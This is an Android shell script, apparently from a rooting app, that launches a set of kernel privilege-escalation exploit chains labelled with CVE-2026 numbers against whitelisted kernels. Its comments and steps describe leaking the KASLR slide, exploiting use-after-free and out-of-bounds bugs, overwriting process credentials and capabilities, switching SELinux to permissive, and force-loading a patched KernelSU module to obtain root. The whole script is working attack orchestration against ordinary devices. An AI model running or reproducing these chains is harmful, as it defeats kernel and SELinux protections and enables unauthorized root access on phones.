#!/system/bin/sh
# ============================================================
# WinPad 提权链统一入口
#
# 用法：sh chain.sh <chain> <backend> <manager_pkg>
#   chain   : 53361 | 53362 | 99233 | 99235 | 99490 | 143204 | 143466 | 97935 | 99491 | hoc
#   backend : ksu | next | sukisu
#
# 三条 HyperBreak 线路（99233 / 99235 / 99490）都是「引擎自己用假 cred 调
# finit_module 把驱动加载进内核」，不需要 rootd socket，也不需要用户态灌
# SELinux 规则：驱动在 permissive 窗口里自己注入规则，post.sh 立刻把 SELinux
# 恢复成 Enforcing。143204 是纯 CVE-2026-143204 的两阶段路线（P1 __sock_wfree
# 置 Permissive 并泄漏 slide；P2 sock_rmem_free 置满 cap_effective 后
# finit_module 加载驱动）。143466 是 CVE-2026-143466（IPV6_ADDRFORM 遗留
# pinet6 UAF）单文件利用：x143466 自己完成泄漏 -> 喷射 -> 逐个关 stale child
# 写 selinux_state / cap_effective -> ko_patch -> finit_module。
# 99491 是本应用原有的 rootd 路线。
#
# PCLM50（OPPO K7 / Android 12 / 内核 4.19.157-perf+）只支持 143204：
# 由 ksu_root 单进程完成 perm -> sig -> cap -> finit_module。
#
# 三条链的 run.sh 都把工作目录硬编码成 /data/local/tmp，文件名也写死
# （cve99233 / cve99235 / cve99490 等），所以这里按原名部署，不另起目录。
#
# 安全约束：
#   * 只接受内置内核白名单，其他内核直接退出
#   * 不重启设备、不卸载内核模块、不修改系统分区
#   * Root 仅本次开机有效，重启后需重新执行
# ============================================================
set -u

CHAIN=${1:-}
BACKEND=${2:-ksu}
MGR_PKG=${3:-}
D=/data/local/tmp
KSU=$D/winpad-ksu
HB=$D/winpad-hb
KERNEL=$(uname -r)
MODEL=$(getprop ro.product.model 2>/dev/null)
HES_MODEL=HES-W00
K7_MODEL=PCLM50
K7_KERNEL=4.19.157-perf+

case "$BACKEND" in
  ksu)    MGR="KernelSU" ;;
  next)   MGR="KernelSU-Next" ;;
  sukisu) MGR="SukiSU Nova" ;;
  *)      MGR=$BACKEND ;;
esac

# 内核白名单：release -> 内核 token（与各链 kernels/<token>.profile 对应）
case "$KERNEL" in
  6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k) TOKEN=g3a7ac1674240 ;;
  6.12.81-android16-6-g52d15df5db87-abogki576042287-4k) TOKEN=g52d15df5db87 ;;
  6.12.81-android16-6-g890797cbdad4-abogki586174351-4k) TOKEN=g890797cbdad4 ;;
  4.19.157-perf+) TOKEN=pclm50 ;;
  *) TOKEN= ;;
esac

say() { echo "[FLOW] $*"; }
fail() { say "$*"; echo "FLOW_RESULT=FAIL"; exit 1; }

case "$MODEL" in
  "$HES_MODEL") : ;;
  "$K7_MODEL") [ "$KERNEL" = "$K7_KERNEL" ] || fail "PCLM50 只适配内核 $K7_KERNEL，本机为 $KERNEL" ;;
  *) fail "型号不在白名单：$MODEL" ;;
esac
[ -n "$TOKEN" ] || fail "内核不在白名单：$KERNEL"
[ -n "$MGR_PKG" ] || fail "缺少管理器包名参数"

# 驱动已加载：什么都不做。三条 HyperBreak 链都会自己再跑一次 finit_module，
# 重复触发内核竞态毫无意义，必须在这里挡住。
if grep -Eq '^(kernelsu|kernelsu_lkm) ' /proc/modules 2>/dev/null; then
  say "KernelSU 已加载，无需重复操作"
  echo "FLOW_RESULT=ALREADY"
  exit 0
fi

[ -r "$KSU/ksu-template.ko" ] || fail "套件不完整：缺少 ksu-template.ko"
[ -x "$KSU/ksud" ] || fail "套件不完整：缺少 ksud"
[ -r "$KSU/syms.txt" ] || fail "套件不完整：缺少 syms.txt"

# ------------------------------------------------------------
# 99491：本应用原有路线，交给已实测的 flow.sh
# ------------------------------------------------------------
if [ "$CHAIN" = "99491" ]; then
  say "走 99491 路线（rootd socket + ksud late-load）"
  sh "$KSU/flow.sh" "$BACKEND" "$MGR_PKG"
  exit $?
fi

# ------------------------------------------------------------
# 143204：纯 CVE-2026-143204 路线（本机实测）
#   HES-W00：P1 -> Permissive + slide，P2 -> cap_effective -> finit_module
#   PCLM50 ：ksu_root 单进程完成同样三阶段（4.19.157）
# ------------------------------------------------------------
if [ "$CHAIN" = "143204" ]; then
  if [ "$KERNEL" = "$K7_KERNEL" ]; then
    [ -x "$HB/cve143204/cve143204-k7-run.sh" ] || fail "套件不完整：缺少 cve143204-k7-run.sh"
    [ -x "$HB/cve143204/ksu_root" ] || fail "套件不完整：缺少 ksu_root"
    [ -x "$KSU/ko_patch" ] || fail "套件不完整：缺少 ko_patch"
    say "管理器后端：$MGR（驱动只认 $MGR_PKG）"
    say "内核 $TOKEN（$KERNEL）"
    say "用户态 ksud：$("$KSU/ksud" -V 2>/dev/null | head -1)"
    say "符号表：$(wc -l < "$KSU/syms.txt" 2>/dev/null) 条（按驱动未定义符号筛选）"
    say "提权链 143204（PCLM50 / 4.19，ksu_root 单进程；失败保留隔离进程，须重启后再试）"
    sh "$HB/cve143204/cve143204-k7-run.sh" "$KSU"
    RC=$?
  else
  HB_KERNEL=6.12.81-android16-6-g890797cbdad4-abogki586174351-4k
  [ "$KERNEL" = "$HB_KERNEL" ] || fail "提权链 $CHAIN 只适配内核 $HB_KERNEL，本机为 $KERNEL"
  [ -x "$HB/cve143204/cve143204-run.sh" ] || fail "套件不完整：缺少 cve143204-run.sh"
  [ -x "$KSU/ko_patch" ] || fail "套件不完整：缺少 ko_patch"
  say "管理器后端：$MGR（驱动只认 $MGR_PKG）"
  say "内核 $TOKEN（$KERNEL）"
  say "用户态 ksud：$("$KSU/ksud" -V 2>/dev/null | head -1)"
  say "符号表：$(wc -l < "$KSU/syms.txt" 2>/dev/null) 条（按驱动未定义符号筛选）"
  say "提权链 143204（纯 143204 两阶段，单次尝试；未命中会保留隔离进程，须重启后再试）"
  sh "$HB/cve143204/cve143204-run.sh" "$MGR_PKG"
  RC=$?
  fi
elif [ "$CHAIN" = "143466" ]; then
  # ------------------------------------------------------------
  # 143466：CVE-2026-143466（IPV6_ADDRFORM 遗留 pinet6 UAF）单文件利用
  #   x143466 自己泄漏 slide / 喷射 / 写 selinux_state 与 cap_effective /
  #   ko_patch / finit_module；成功后挂起持有 fd（不可强杀）。
  # ------------------------------------------------------------
  HB_KERNEL=6.12.81-android16-6-g890797cbdad4-abogki586174351-4k
  [ "$KERNEL" = "$HB_KERNEL" ] || fail "提权链 $CHAIN 只适配内核 $HB_KERNEL，本机为 $KERNEL"
  [ -x "$HB/cve143466/cve143466-run.sh" ] || fail "套件不完整：缺少 cve143466-run.sh"
  [ -x "$HB/cve143466/x143466" ] || fail "套件不完整：缺少 x143466"
  [ -x "$KSU/ko_patch" ] || fail "套件不完整：缺少 ko_patch"
  say "管理器后端：$MGR（驱动只认 $MGR_PKG）"
  say "内核 $TOKEN（$KERNEL）"
  say "用户态 ksud：$("$KSU/ksud" -V 2>/dev/null | head -1)"
  say "符号表：$(wc -l < "$KSU/syms.txt" 2>/dev/null) 条（按驱动未定义符号筛选）"
  say "提权链 143466（IPV6_ADDRFORM 遗留 pinet6 UAF；未命中自动重试，成功后挂起进程不可强杀）"
  sh "$HB/cve143466/cve143466-run.sh" "$MGR_PKG"
  RC=$?
elif [ "$CHAIN" = "53362" ]; then
  # ------------------------------------------------------------
  # 53362：CVE-2026-53362（IPv6 fraggap 15B 越界写 → sock_rmem_free 5 写）
  #   exp53362 自己泄漏 slide/cred/pfn、触发、5 写（caps + selinux_state）、
  #   ko_patch、finit_module；退出即释放（不挂起进程）。
  # ------------------------------------------------------------
  HB_KERNEL=6.12.81-android16-6-g890797cbdad4-abogki586174351-4k
  [ "$KERNEL" = "$HB_KERNEL" ] || fail "提权链 $CHAIN 只适配内核 $HB_KERNEL，本机为 $KERNEL"
  [ -x "$HB/cve53362/cve53362-run.sh" ] || fail "套件不完整：缺少 cve53362-run.sh"
  [ -x "$HB/cve53362/exp53362" ] || fail "套件不完整：缺少 exp53362"
  [ -x "$KSU/ko_patch" ] || fail "套件不完整：缺少 ko_patch"
  say "管理器后端：$MGR（驱动只认 $MGR_PKG）"
  say "内核 $TOKEN（$KERNEL）"
  say "用户态 ksud：$("$KSU/ksud" -V 2>/dev/null | head -1)"
  say "符号表：$(wc -l < "$KSU/syms.txt" 2>/dev/null) 条（按驱动未定义符号筛选）"
  say "提权链 53362（IPv6 fraggap 越界写 → sock_rmem_free 5 写；干净 boot 实测 7/7）"
  sh "$HB/cve53362/cve53362-run.sh" "$MGR_PKG"
  RC=$?
elif [ "$CHAIN" = "53361" ]; then
  # ------------------------------------------------------------
  # 53361：CVE-2026-53361（AF_UNIX GC 失步 → pipe_buffers UAF → cred 直改）
  #   exp53361 --handoff 单文件完成：泄漏 slide、UAF 任意物理读写、
  #   tracefs 捕获并直接 patch 当前 cred、物理写 selinux_state 1→0、
  #   ko_patch、finit_module、恢复 enforcing=1。
  #   成功后保留 2 个 root keepalive 子进程（重启清理）。
  #   释放管道之后的 Step9 轮转失败须重启后再试（写 REBOOT_REQUIRED=1）。
  # ------------------------------------------------------------
  HB_KERNEL=6.12.81-android16-6-g890797cbdad4-abogki586174351-4k
  [ "$KERNEL" = "$HB_KERNEL" ] || fail "提权链 $CHAIN 只适配内核 $HB_KERNEL，本机为 $KERNEL"
  [ -x "$HB/cve53361/cve53361-run.sh" ] || fail "套件不完整：缺少 cve53361-run.sh"
  [ -x "$HB/cve53361/exp53361" ] || fail "套件不完整：缺少 exp53361"
  [ -x "$KSU/ko_patch" ] || fail "套件不完整：缺少 ko_patch"
  say "管理器后端：$MGR（驱动只认 $MGR_PKG）"
  say "内核 $TOKEN（$KERNEL）"
  say "用户态 ksud：$("$KSU/ksud" -V 2>/dev/null | head -1)"
  say "符号表：$(wc -l < "$KSU/syms.txt" 2>/dev/null) 条（按驱动未定义符号筛选）"
  say "提权链 53361（AF_UNIX GC 失步 → pipe_buffers UAF → cred 直改；干净 boot 实测通过）"
  sh "$HB/cve53361/cve53361-run.sh" "$MGR_PKG" "$BACKEND"
  RC=$?
elif [ "$CHAIN" = "97935" ]; then
  # ------------------------------------------------------------
  # 97935：CVE-2026-97935 + CVE-2026-99163 tracefs hist UAF
  #   全程保持 SELinux Enforcing=1（不改 selinux_state），原地写 cred 与
  #   AVC 节点后 init_module(allow_shell=1) 加载驱动，进入 ksu 域完成收尾。
  #   单次尝试，失败后禁止在同一开机重试。
  # ------------------------------------------------------------
  HB_KERNEL=6.12.81-android16-6-g890797cbdad4-abogki586174351-4k
  [ "$KERNEL" = "$HB_KERNEL" ] || fail "提权链 $CHAIN 只适配内核 $HB_KERNEL，本机为 $KERNEL"
  [ -x "$HB/cve97935/cve97935-run.sh" ] || fail "套件不完整：缺少 cve97935-run.sh"
  [ -x "$HB/cve97935/cve97935" ] || fail "套件不完整：缺少 cve97935"
  say "管理器后端：$MGR（驱动只认 $MGR_PKG）"
  say "内核 $TOKEN（$KERNEL）"
  say "用户态 ksud：$("$KSU/ksud" -V 2>/dev/null | head -1)"
  say "符号表：$(wc -l < "$KSU/syms.txt" 2>/dev/null) 条（按驱动未定义符号筛选）"
  say "提权链 97935（tracefs hist UAF，全程 Enforcing=1；单次尝试，失败须手动重启）"
  sh "$HB/cve97935/cve97935-run.sh" "$MGR_PKG" "$BACKEND"
  RC=$?
else
  # ------------------------------------------------------------
  # 99233 / 99235 / 99490：HyperBreak 线路
  # ------------------------------------------------------------
  case "$CHAIN" in
    99233|99235|99490|97935) ;;
    *) fail "未知提权链：$CHAIN" ;;
  esac

  # 三条 HyperBreak 链只适配这一个内核：profile 里全是本内核的绝对符号地址，
  # 换内核必然往错误位置写。完整 release 字符串必须逐位相等，只比 token 不够。
  HB_KERNEL=6.12.81-android16-6-g890797cbdad4-abogki586174351-4k
  [ "$KERNEL" = "$HB_KERNEL" ] || fail "提权链 $CHAIN 只适配内核 $HB_KERNEL，本机为 $KERNEL"

  # profile 按当前内核分发
  PROFILE=$HB/cve$CHAIN/kernels/$TOKEN.profile
  [ -s "$PROFILE" ] || fail "提权链 $CHAIN 没有适配本内核（$TOKEN）的 profile"
  cp -f "$PROFILE" "$D/cve$CHAIN.profile" || fail "准备 profile 失败"

  # 驱动（ko）与用户态（ksud）由 App 按所选后端部署到 KSU 目录，这里改名成
  # 各链 run.sh 期望的文件名，避免为每个后端各拷一份。
  KO_SRC=$D/cve$CHAIN-manager.ko
  KSUD_SRC=$D/cve$CHAIN-ksud
  cp -f "$KSU/ksu-template.ko" "$KO_SRC" || fail "准备驱动失败"
  cp -f "$KSU/ksud" "$KSUD_SRC" || fail "准备 ksud 失败"
  chmod 755 "$KSUD_SRC" 2>/dev/null
  # 符号表：App 已按当前驱动的未定义符号从全量表现筛，0 缺失才会走到这里
  cp -f "$KSU/syms.txt" "$D/cve$CHAIN-syms.txt" || fail "准备符号表失败"

  KOPATCH=$HB/cve99233/ko_patch
  [ -x "$KOPATCH" ] || fail "套件不完整：缺少 ko_patch"

  # post.sh 会从 KSU_LIB_DIR 取东西，指向 App 的部署目录
  mkdir -p "$HB/ksu" 2>/dev/null
  cp -f "$KSUD_SRC" "$HB/ksu/ksud" 2>/dev/null

  say "管理器后端：$MGR（驱动只认 $MGR_PKG）"
  say "内核 $TOKEN（$KERNEL）"
  say "提权链 $CHAIN，profile $TOKEN"
  say "用户态 ksud：$("$KSUD_SRC" -V 2>/dev/null | head -1)"
  say "符号表：$(wc -l < "$KSU/syms.txt" 2>/dev/null) 条（按驱动未定义符号筛选）"

  # 三条链共用的环境变量
  export CVE99233_MANAGER_PKG="$MGR_PKG"
  export CVE99235_MANAGER_PKG="$MGR_PKG"
  export CVE99490_MANAGER_PKG="$MGR_PKG"
  export CVE99233_KSUD="$KSUD_SRC"
  export CVE99235_KSUD="$KSUD_SRC"
  export CVE99490_KSUD="$KSUD_SRC"
  export CVE99233_KSU_LIB_DIR="$HB/ksu"
  export CVE99235_KSU_LIB_DIR="$HB/ksu"
  export CVE99490_KSU_LIB_DIR="$HB/ksu"
  export CVE99233_SELINUX_HIDE=1
  export CVE99235_SELINUX_HIDE=1
  export CVE99490_SELINUX_HIDE=1
  export CVE99233_SU_COMPAT=1
  export CVE99235_SU_COMPAT=1
  export CVE99490_SU_COMPAT=1
  export CVE99233_KERNEL_UMOUNT=1
  export CVE99235_KERNEL_UMOUNT=1
  export CVE99490_KERNEL_UMOUNT=1
  export CVE99233_ADB_ROOT=0
  export CVE99235_ADB_ROOT=0
  export CVE99490_ADB_ROOT=0

  RC=1
  case "$CHAIN" in
    99233)
      # 首条线路：tracefs 传统写 / UMH。引擎自己取 slide（slide 子命令）
      export CC99233_PROFILE="$D/cve99233.profile"
      export CVE99233_ENGINE="$HB/cve99233/cve99233"
      export CVE99233_NATIVE_PAYLOAD="$HB/cve99233/cve99233-payload"
      export CVE99233_POST="$HB/cve99233/cve99233-post.sh"
      export CVE99233_MANAGER_KO="$KO_SRC"
      export CVE99233_SYMS="$D/cve99233-syms.txt"
      export CVE99233_KO_PATCH="$KOPATCH"
      say "运行 99233 提权链（tracefs 传统写 / UMH，约 30-90 秒）"
      sh "$HB/cve99233/cve99233-native-run.sh"
      RC=$?
      ;;
    99235)
      # 首条线路：tracefs hist 写。slide 借用同套 98499 UHID anchor（cve99235-anchor）
      export CVE99235_PROFILE="$D/cve99235.profile"
      export CC99233_PROFILE="$D/cve99233.profile"
      export CVE99235_ENGINE="$HB/cve99235/cve99235"
      export CVE99235_ANCHOR="$HB/cve99235/cve99235-anchor"
      export CVE99235_POST="$HB/cve99235/cve99235-post.sh"
      export CVE99235_MANAGER_KO="$KO_SRC"
      export CVE99235_SYMS="$D/cve99235-syms.txt"
      export CVE99235_KO_PATCH="$KOPATCH"
      export CVE99235_PAYLOAD="$HB/cve99235/cve99235-payload.hex"
      export CVE99235_METHOD=native
      say "运行 99235 提权链（tracefs hist 写，约 30-90 秒）"
      sh "$HB/cve99235/cve99235-run.sh"
      RC=$?
      ;;
    99490)
      # 首条线路：Wacom fake-parse 写。slide 必须先用 wprobe 取到再传入
      export CVE99490_PROFILE="$D/cve99490.profile"
      export CVE99490_ENGINE="$HB/cve99490/cve99490"
      export CVE99490_POST="$HB/cve99490/cve99490-post.sh"
      export CVE99490_MANAGER_KO="$KO_SRC"
      export CVE99490_SYMS="$D/cve99490-syms.txt"
      export CVE99490_KO_PATCH="$KOPATCH"
      say "获取 KASLR slide（99490 wprobe）"
      WLOG=$D/cve99490-wprobe.log
      "$HB/cve99490/cve99490" wprobe 128 1500 > "$WLOG" 2>&1
      WRC=$?
      SL=$(sed -n 's/.*slide=\(0x[0-9a-f][0-9a-f]*\).*/\1/p' "$WLOG" | tail -1)
      say "wprobe rc=$WRC slide=${SL:-fail}"
      [ -n "$SL" ] || { tail -10 "$WLOG" 2>/dev/null; fail "wprobe 没拿到 slide"; }
      export CVE99490_SLIDE="$SL"
      say "运行 99490 提权链（Wacom fake-parse 写，约 60-180 秒）"
      sh "$HB/cve99490/cve99490-run.sh"
      RC=$?
      ;;
  esac
fi

# 链报告内核现场已不可恢复时，只有重启一条路（应用不自动重启）
if grep -lq 'REBOOT_REQUIRED=1' "$D"/cve$CHAIN*.log "$D/cve$CHAIN.done" 2>/dev/null; then
  say "链报告内核现场已不可恢复，需要重启设备"
  say "（本应用不会自动重启，请手动重启后再试）"
  echo "FLOW_RESULT=REBOOT_REQUIRED"
  exit 3
fi

if grep -Eq '^(kernelsu|kernelsu_lkm) ' /proc/modules 2>/dev/null; then
  say "KernelSU 已加载：$(grep -E '^(kernelsu|kernelsu_lkm) ' /proc/modules)"
  ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null)
  if [ "$ENF" = "1" ]; then
    say "SELinux 处于强制模式"
  else
    say "警告：SELinux 未回到强制模式（enforce=$ENF）"
  fi
  # su 入口由内核 su_compat 把 execve("/system/bin/su") 重定向到 /data/adb/ksud；
  # /system/bin/su 文件本身不存在，必须用完整路径，不能靠 PATH 搜索。
  SUD=$(/system/bin/su -c 'id' 2>/dev/null)
  if ! printf '%s' "$SUD" | grep -q 'uid=0'; then
    SUD=$(su -c 'id' 2>/dev/null)
  fi
  if printf '%s' "$SUD" | grep -q 'uid=0'; then
    say "su 验证通过：$SUD"
  else
    say "提示：模块已加载，但当前 shell 调用 su 未通过，请在 $MGR 管理器中确认"
  fi
  say "临时 Root：重启后失效；禁止执行 ksud unload"
  echo "FLOW_RESULT=OK"
  exit 0
fi

say "提权链未成功（exit=$RC），日志在 $D/cve$CHAIN*.log"
fail "KernelSU 模块未加载"
